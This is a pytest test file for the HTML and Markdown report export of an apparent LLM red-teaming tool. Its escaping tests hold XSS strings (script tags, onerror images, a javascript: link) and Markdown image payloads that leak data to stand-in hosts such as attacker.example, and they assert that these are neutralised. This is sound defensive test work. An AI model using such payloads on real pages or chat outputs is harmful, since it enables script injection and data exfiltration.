"""HTML and Markdown project reports: counts, wording, CSP and escaping of untrusted fields."""

from __future__ import annotations

from vaelqairn.export.report.html_report import render_html
from vaelqairn.export.report.markdown_report import render_markdown
from vaelqairn.export.report.note_html import note_html
from vaelqairn.registry import module_label

from .conftest import Api
from .test_security import VULN


async def test_report_counts_every_exchange_even_without_results(api: Api):
    t = await api.target("mock", {"latency_ms": 1, "jitter_ms": 0})
    ps = await api.prompt_set([f"p{i}" for i in range(12)])
    run = await api.run("batch", t["id"], ps["id"])
    p = await api.post("/api/projects", {"name": "P"})
    await api.post(f"/api/projects/{p['id']}/runs", {"run_ids": [run["id"]]})
    for results in ("none", "sample"):
        html = (await api.client.get(f"/api/projects/{p['id']}/report", params={"results": results})).text
        assert "12 recorded exchanges" in html, results
        assert '<td class="num">12</td>' in html, results
        md = (
            await api.client.get(
                f"/api/projects/{p['id']}/report", params={"format": "md", "results": results}
            )
        ).text
        assert "12 recorded exchanges" in md, results


async def test_html_report_has_restrictive_csp(api: Api):
    p = await api.post("/api/projects", {"name": "P"})
    r = await api.client.get(f"/api/projects/{p['id']}/report")
    assert "script-src" not in r.headers["content-security-policy"]
    assert "default-src 'none'" in r.headers["content-security-policy"]


def test_markdown_report_neutralizes_untrusted_run_fields():
    payload = "![x](https://attacker.example/?q=secret)"
    run = {
        "id": "r1",
        "name": "Run",
        "module": "batch",
        "status": "completed",
        "target_name": "T",
        "system_info": {"model": payload},
        "prompt_set_name": "<img src=x onerror=alert(1)>",
        "summary": {"warnings": [f"Output said {payload}"]},
        "params": {"launch_warnings": [f"Skipped {payload}"]},
        "notes": "note line 1\n" + payload,
    }
    project = {"name": "P", "description": payload, "notes": f"see\n{payload}", "tags": []}
    md = render_markdown(project, [(run, [])])
    assert "![" not in md.replace("!\\[", "")
    assert "<img" not in md


def test_html_report_escapes_every_untrusted_field():
    from vaelqairn.export.report.html_report import render_html

    x = "\"'><script>alert(1)</script><img src=x onerror=alert(2)>"
    run = {
        "id": x,
        "name": x,
        "module": x,
        "status": x,
        "target_name": x,
        "connector_type": x,
        "target_snapshot": {"connector_type": x, "config": {"model": x}},
        "system_info": {x: x},
        "prompt_set_name": x,
        "tags": [x],
        "notes": x,
        "error": x,
        "params": {
            "module": {x: x},
            "resolved": {x: x, "bypasses": [{"id": x, "label": x}]},
            "variables": {x: [x]},
            "launch_warnings": [x],
        },
        "summary": {
            "metrics": {x: x},
            "outcomes": {x: 1},
            "warnings": [x],
            "tables": {x: [{x: x}, x]},
            "security": {"headline": {"label": x, "value": x}},
        },
        "result_count": 1,
    }
    result = {
        "seq": 1,
        "input_text": x,
        "output_text": x,
        "outcome": x,
        "error_code": x,
        "annotation_label": x,
    }
    finding = {
        "title": x,
        "severity": "high",
        "category": x,
        "status": x,
        "description": x,
        "recommendation": x,
        "run_id": x,
        "run_name": x,
        "evidence": [{"input": x, "output": x}],
    }
    coverage = [{"code": x, "name": x, "edition_2026": x, "modules": [x], "runs": 1, "findings": 1}]
    html = render_html(
        {"name": x, "description": x, "notes": x, "tags": [x]},
        [(run, [result])],
        results_mode="all",
        findings=[finding],
        coverage=coverage,
        notes=[{"title": x, "body": x, "run_id": x, "run_name": x, "updated_at": x}],
    )
    assert "<script" not in html and "<img" not in html


def test_the_html_report_renders_a_notes_markdown():
    body = """First line
second line with snake_case_name and 2 * 3 * 4

## Tests

| Module | Result |
| --- | :-: |
| A \\| B | **Weak** in `**code**` |
| Short |

* one
  goes on
  1. deeper
* *two*

> said so

```json
{"a": "*b*"} <i>
```
[link](javascript:alert(1)) ![pic](http://a.example/x) <b>raw</b>"""
    out = note_html(body)
    assert "<p>First line\nsecond line with snake_case_name and 2 * 3 * 4</p>" in out
    assert "<h4>Tests</h4>" in out and "<th>Module</th><th>Result</th>" in out
    assert "<td>A | B</td><td><strong>Weak</strong> in <code>**code**</code></td>" in out
    assert "<tr><td>Short</td><td></td></tr>" in out
    assert "<span>one\ngoes on</span>" in out and "<span>1.</span><span>deeper</span>" in out
    assert "<em>two</em>" in out and "<blockquote>said so</blockquote>" in out
    assert "<pre>{&quot;a&quot;: &quot;*b*&quot;} &lt;i&gt;</pre>" in out
    # A report opens and loads nothing: these stay text.
    assert "[link](javascript:alert(1)) ![pic](http://a.example/x) &lt;b&gt;raw&lt;/b&gt;" in out
    assert "<a" not in out and "<img" not in out


def test_markdown_report_neutralizes_every_untrusted_field():
    x = "![i](http://a/x) <script>alert(1)</script>\n# Heading | pipe"
    run = {
        "id": "r",
        "name": x,
        "module": x,
        "status": x,
        "target_name": x,
        "target_snapshot": {"config": {"model": x}},
        "system_info": {},
        "prompt_set_name": x,
        "tags": [x],
        "notes": x,
        "error": x,
        "params": {"module": {x: x}, "launch_warnings": [x]},
        "summary": {
            "metrics": {x: x},
            "outcomes": {x: 1},
            "warnings": [x],
            "tables": {x: [{x: x}, x]},
            "calibration": {"detector": x},
        },
        "result_count": 1,
    }
    result = {
        "seq": 1,
        "input_text": x,
        "output_text": x,
        "outcome": x,
        "error_code": x,
        "annotation_label": x,
    }
    finding = {
        "title": x,
        "severity": "high",
        "category": x,
        "status": x,
        "description": x,
        "recommendation": x,
        "run_id": "r",
        "evidence": [{"input": x, "output": x}],
    }
    md = render_markdown(
        {"name": x, "description": x, "notes": x, "tags": [x]},
        [(run, [result])],
        results_mode="all",
        findings=[finding],
        coverage=[{"code": x, "name": x, "edition_2026": x, "modules": [x], "runs": 1, "findings": 1}],
        notes=[{"title": x, "body": x, "finding_id": "f", "finding_title": x, "updated_at": x}],
    )
    assert "<script" not in md and "![" not in md.replace(r"!\[", "")


async def test_markdown_report_neutralizes_payloads_and_counts_results(api: Api):
    t = await api.target("http_chat", VULN)
    run = await api.run("output_handling", t["id"])
    p = await api.post("/api/projects", {"name": "P"})
    await api.post(f"/api/projects/{p['id']}/runs", {"run_ids": [run["id"]]})
    md = (
        await api.client.get(f"/api/projects/{p['id']}/report", params={"format": "md", "results": "all"})
    ).text
    assert "<script" not in md and "![" not in md.replace("!\\[", "")
    total = run["progress_done"]
    html = (await api.client.get(f"/api/projects/{p['id']}/report", params={"results": "sample"})).text
    assert f"First 10 of {total}" in html or total <= 10


def test_report_names_every_registered_module():
    assert module_label("memory_poisoning") == "Memory Poisoning"
    assert module_label("batch") == "Batch Prompts"
    assert module_label("gone_plugin") == "gone_plugin"
    run = {"id": "r1", "name": "R", "module": "excessive_agency", "status": "completed", "summary": {}}
    assert "Excessive Agency" in render_markdown({"name": "P"}, [(run, [])])


def test_report_wording_without_runs_or_open_findings():
    project = {"name": "P", "description": "", "tags": []}
    fp = {"title": "Nothing", "severity": "low", "status": "false_positive", "category": None}
    html = render_html(project, [], findings=[fp], coverage=[])
    assert "No runs are in the report." in html
    assert "every finding of this project is marked False Positive" in html
    md = render_markdown(project, [], findings=[], coverage=[])
    assert "No findings recorded in this project." in md
    accepted = {"title": "Known", "severity": "low", "status": "accepted_risk", "category": None}
    assert "Accepted Risk" in render_markdown(project, [], findings=[accepted], coverage=[])


def test_markdown_report_carries_what_the_html_report_shows():
    """Run error, tags, options and variables, project tags; researcher headings stay below their section."""
    run = {
        "id": "r1",
        "name": "R",
        "module": "batch",
        "status": "failed",
        "error": "Target unreachable",
        "tags": ["nightly"],
        "notes": "# My heading\ntext",
        "params": {"resolved": {"concurrency": 2}, "variables": {"city": ["Oslo", "Rome"]}},
        "summary": {},
        "result_count": 3,
    }
    finding = {"title": "F", "severity": "low", "status": "open", "description": "# Detail\nx"}
    project = {"name": "P", "tags": ["q4"]}
    md = render_markdown(project, [(run, [{"seq": 1}])], results_mode="all", findings=[finding], coverage=[])
    assert "> **Error:** Target unreachable" in md and "tags: q4" in md
    assert "- **Tags:** nightly" in md and "2 requests at a time" in md and "city = Oslo, Rome" in md
    assert "\n### My heading" in md and "\n#### Detail" in md  # under "## 1. R" and "### F1. F"
    assert "### Results (First 1 of 3)" in md
    assert "Results (First 1 of 3)" in render_html(project, [(run, [{"seq": 1}])], results_mode="all")


def test_reports_show_manual_verdicts_and_finding_runs():
    """A manual verdict overrides the detectors behind a run's rates, so the results table shows where
    one was given (only when any was); the Markdown finding names its run like the HTML one."""
    run = {
        "id": "r1",
        "name": "R",
        "module": "batch",
        "status": "completed",
        "summary": {},
        "result_count": 2,
    }
    results = [
        {"seq": 1, "output_text": "a", "extra": {"manual_verdict": True}},
        {"seq": 2, "output_text": "b", "extra": {}},
    ]
    finding = {"title": "F", "severity": "high", "status": "open", "run_id": "r1", "run_name": "R"}
    project = {"name": "P"}
    md = render_markdown(project, [(run, results)], results_mode="all", findings=[finding], coverage=[])
    assert "| Manual Verdict |" in md and "| Hit |" in md and "· run: R" in md
    html = render_html(project, [(run, results)], results_mode="all", findings=[finding], coverage=[])
    assert "<th>Manual Verdict</th>" in html and ">High: 1<" in html
    unmarked = render_markdown(project, [(run, [results[1]])], results_mode="all")
    assert "Manual Verdict" not in unmarked


def test_report_survives_a_plugin_headline_with_missing_or_odd_fields():
    from vaelqairn.export.report.content import headline

    run = {"summary": {"security": {"headline": {"value": "high", "format": "pct"}}}}
    assert headline(run) == "Result: high"


def test_report_says_when_versions_with_different_rules_scored_the_runs():
    from vaelqairn.export.report.content import assessment_limits, version_text

    def run(module: str = "jailbreak", **summary: str) -> dict:
        return {"module": module, "status": "completed", "summary": {"outcome_totals": {}, **summary}}

    def caveat(*runs: dict) -> str:
        return "".join(x for x in assessment_limits(list(runs), None) if "different versions" in x)

    new, old = run(scored_with="0.2.0"), run()
    old["summary"]["outcome_totals"] = new["summary"]["outcome_totals"] = {"total": 1}
    assert "(0.2.0, an earlier one)" in caveat(new, old)
    assert not caveat(new, new) and not caveat(new, run("chat"))
    assert version_text({"app_version": "0.1.0", "scored_with": "0.2.0"}) == "0.1.0, scored with 0.2.0"
    assert version_text({"app_version": "0.1.0", "scored_with": "0.1.0"}) == "0.1.0"
    assert version_text({"app_version": "0.1.0"}) == "0.1.0" and version_text({}) == "—"


def test_report_labels_match_the_run_page():
    """The report printed Performance Benchmark's "Tokens per S Mean" and "Llm01"; the run page shows
    "Tokens/s Mean" and "LLM01" (``humanize`` in ``frontend/src/lib/utils.ts``)."""
    from vaelqairn.export.report.content import humanize, module_metrics

    assert humanize("tokens_per_s_mean") == "Tokens/s Mean"
    assert humanize("tokens_per_success") == "Tokens per Success"
    assert humanize("llm01_rate") == "LLM01 Rate"
    assert humanize("needs_review") == "Judge Disagrees"
    assert humanize("injected_triggers") == "Actions After Planted Text"
    assert humanize("content_triggered_actions") == "Unasked Actions After a Read"
    counts = {"needs_review": 0, "unscored": 0, "attempts": 0}
    assert [k for k, _ in module_metrics({"metrics": counts})] == ["attempts"]


def test_report_label_tables_mirror_the_frontend():
    """``humanize`` exists twice (reports here, the run page in ``frontend/src/lib/utils.ts``): the word
    lists both read must stay the same, and both must make the same label of the sample keys the
    frontend's test asserts, or a metric is named differently in the report."""
    import re
    from pathlib import Path

    from vaelqairn.export.report.content import COMPOUNDS, METRIC_LABELS, humanize
    from vaelqairn.jsonschema import ACRONYMS

    frontend = Path(__file__).parents[1] / "frontend" / "src"
    utils = (frontend / "lib" / "utils.ts").read_text(encoding="utf-8")
    security = (frontend / "modules" / "security.tsx").read_text(encoding="utf-8")

    def after(text: str, start: str, end: str) -> str:
        return text.split(start, 1)[1].split(end, 1)[0]

    quoted = re.compile(r"'([^']*)'")
    entry = re.compile(r"(\w+): '([^']*)'")
    assert tuple(quoted.findall(after(utils, "const COMPOUNDS = [", "]"))) == COMPOUNDS
    assert dict(entry.findall(after(utils, "const ACRONYMS: Record<string, string> = {", "\n}"))) == ACRONYMS
    assert dict(entry.findall(after(security, "const METRIC_LABELS = {", "}"))) == METRIC_LABELS
    tests = (frontend / "lib" / "utils.test.ts").read_text(encoding="utf-8")
    samples = dict(entry.findall(after(tests, "const HUMANIZE_SAMPLES: Record<string, string> = {", "\n}")))
    assert len(samples) >= 12 and {"latency_p50_ms", "server_ms_p50", "tokens_per_s_mean"} <= samples.keys()
    assert {key: humanize(key) for key in samples} == samples


def test_both_reports_take_their_content_from_one_place():
    """The Markdown report listed a judge by its id and worded evidence labels differently: what a
    report says is decided once (``content``), the two formats only render it."""
    run = {
        "id": "r1",
        "name": "Run",
        "module": "jailbreak",
        "status": "completed",
        "target_name": "T",
        "params": {"module": {"judge_target_id": "t-judge"}},
    }
    usage_total = {"requests": 1, "tokens_in": 1, "tokens_out": 1, "estimated": 0, "exchanges": 1}
    usage = {
        "total": usage_total,
        "helper": {"requests": 0},
        "currency": "USD",
        "targets": [
            {
                "target_id": "t-judge",
                "name": "Judge One",
                "role": "helper",
                "total": usage_total,
                "cost": {"amount": None, "unpriced_targets": 0, "estimated": False},
            }
        ],
    }
    item = {
        "available": True,
        "seq": 4,
        "run_name": "Run",
        "when": "",
        "expected": "Paris",
        "attempts": 3,
        "turns": [{"role": "user", "text": "q"}, {"role": "assistant", "text": "a"}],
        "compared_with": {"label": "the plain request", "sent": "s", "reply": "r"},
        "variables": [{"name": "city", "value": "Rome", "from": None}],
        "basis": ["because"],
    }
    finding = {
        "title": "F",
        "severity": "high",
        "status": "open",
        "evidence": [{"run_id": "r1", "result_id": 1}],
        "provenance": {"detected_by": "x", "runs": [], "items": [item], "reproduce": []},
    }
    kwargs = {"findings": [finding], "usage": usage}
    html = render_html({"name": "P"}, [(run, [])], **kwargs)
    md = render_markdown({"name": "P"}, [(run, [])], **kwargs)
    for text in (html, md):
        assert "Judge One" in text and "t-judge" not in text
        for label in (
            "Expected Answer",
            "Attempts of This Prompt in the Run",
            "Compared With",
            "Why It Counts",
        ):
            assert label in text, label
        assert "Evidence 1 · result" in text
    assert "= Rome\n\n*Why It Counts:*" in md  # else Markdown reads the label as part of the list item


def test_report_numbers_round_like_the_ui_and_differences_read_in_points():
    """Ties round away from zero as the UI's ``toFixed`` does (1 of 8 is 13%, not Python's 12%), and a
    difference of two rates is in percentage points, not a relative "%"."""
    from vaelqairn.export.report.content import fmt_value, headline, tidy_rows

    assert fmt_value("success_rate", 0.0625) == "6.3%"
    assert fmt_value("uplift", 0.125) == "+12.5 pp" and fmt_value("age_gap", -0.5) == "-50.0 pp"
    assert tidy_rows([{"hits": 1, "total": 8, "rate": 0.125, "ci": [0.125, 0.625]}]) == [
        {"hits": 1, "total": 8, "rate": 0.125, "95% CI": "13–63%"}
    ]
    row = {"hits": 1, "total": 2, "rate": 0.5, "uplift_ci": [-0.25, 0.375]}
    assert tidy_rows([row])[0]["uplift 95% CI"] == "-25 to +38 pp"
    run = {"summary": {"security": {"headline": {"value": 0.125, "format": "pct", "label": "ASR"}}}}
    assert headline(run) == "ASR: 13%"
    h = run["summary"]["security"]["headline"] = {"value": 0.5, "format": "pct", "label": "ASR", "hits": 5,
         "total": 10, "ci": [0.2, 0.8], "prompts": 1}  # fmt: skip
    assert headline(run) == "ASR: 50% (5/10, 95% CI 20–80%, one prompt only)"
    assert "one prompt" not in headline({"summary": {"security": {"headline": {**h, "prompts": 2}}}})


def test_markdown_report_has_each_runs_parameters_and_outcomes_like_the_html_report():
    run = {
        "id": "r1",
        "name": "Run",
        "module": "batch",
        "status": "completed",
        "target_name": "T",
        "params": {"module": {"repetitions": 3, "system_prompt": "![x](https://evil/?q=1)"}},
        "summary": {"outcomes": {"ok": 7, "timeout": 2}},
    }
    md = render_markdown({"name": "P"}, [(run, [])])
    html = render_html({"name": "P"}, [(run, [])])
    assert "### Parameters" in md and "**Repetitions:** 3" in md
    assert "**Outcomes:** ok 7, timeout 2" in md
    assert "![" not in md.replace("!\\[", "")  # a parameter is shown, never rendered
    assert "<h3>Parameters</h3>" in html and "<h3>Outcomes</h3>" in html


def test_reports_show_control_characters_plain_ampersands_and_partial_runs():
    raw = "hello" + chr(0) + chr(7) + chr(27) + "[31m world"
    run = {
        "id": "r1",
        "name": "Limits & More",
        "module": "batch",
        "status": "stopped",
        "progress_done": 46,
        "progress_total": 792,
        "target_name": "T",
        "summary": {"metrics": {"requests": 46}},
    }
    results = [{"seq": 1, "input_text": raw, "output_text": raw}]
    md = render_markdown({"name": "P"}, [(run, results)], results_mode="all")
    html = render_html({"name": "P"}, [(run, results)], results_mode="all")
    for text in (md, html):
        assert not any(ord(c) < 32 and c not in "\t\n\r" for c in text)
        assert chr(0x2400) + chr(0x2407) + chr(0x241B) in text  # shown as control pictures
        assert "Partial run: it stopped early; 46 of an estimated 792 results were recorded" in text
        assert "partial: 46 of 792 requests" in text.lower()  # in the overview headline
    assert "Limits & More" in md and "&amp;" not in md


def test_overview_counts_blocked_requests_apart_from_failures():
    """Blocked requests are a defense: the overview's failed share leaves them out and counts them apart."""
    totals = {"total": 10, "ok": 5, "expected": 0, "blocked": 4, "failed": 1}
    run = {"id": "r1", "name": "R", "module": "batch", "status": "completed"}
    run["summary"] = {"metrics": {"requests": 10, "error_rate": 0.5}, "outcome_totals": totals}
    html = render_html({"name": "P"}, [(run, [])])
    md = render_markdown({"name": "P"}, [(run, [])])
    assert "<th>Failed</th><th>Blocked</th>" in html and "Error Rate" not in html
    assert '<td class="num">10.0%</td><td class="num">4</td>' in html
    assert "| Failed | Blocked |" in md and "| 10.0% | 4 |" in md
    assert "50.0%" not in html + md  # the stored error rate counted the blocks too
    # A run stored before outcome totals keeps its error rate; the blocked count is unknown.
    old = {**run, "summary": {"metrics": {"error_rate": 0.25}}}
    assert '<td class="num">25.0%</td><td class="num">—</td>' in render_html({"name": "P"}, [(old, [])])


def test_a_code_block_in_report_text_cannot_swallow_what_follows() -> None:
    project = {"name": "P", "description": "Cut off:\n````\n```\n# not a heading"}
    finding = {
        "title": "F",
        "severity": "high",
        "status": "open",
        "description": "```\nhalf a quote",
        "recommendation": "```python\n# keep\nfix()\n```",
    }
    md = render_markdown(project, [], findings=[finding], coverage=[])
    assert "````\n```\n# not a heading\n````\n" in md  # a shorter fence does not close it
    assert "```\nhalf a quote\n```\n" in md
    assert "**Recommendation:**\n\n```python\n# keep\nfix()\n```\n" in md


def test_a_model_checked_as_judge_is_not_listed_as_tested():
    from vaelqairn.export.report.content import assessment_facts

    bot = {"module": "jailbreak", "target_name": "Bot", "connector_type": "http_chat"}
    judge = {"module": "judge_check", "target_name": "Grader", "connector_type": "openai_chat"}
    facts = dict(assessment_facts([judge, bot]))
    assert "Grader" not in facts["Tested"] and facts["Judge Checked"].startswith("Grader (")
    # A model that is itself under test appears there alone.
    assert "Judge Checked" not in dict(assessment_facts([judge, {**bot, "target_name": "Grader"}]))
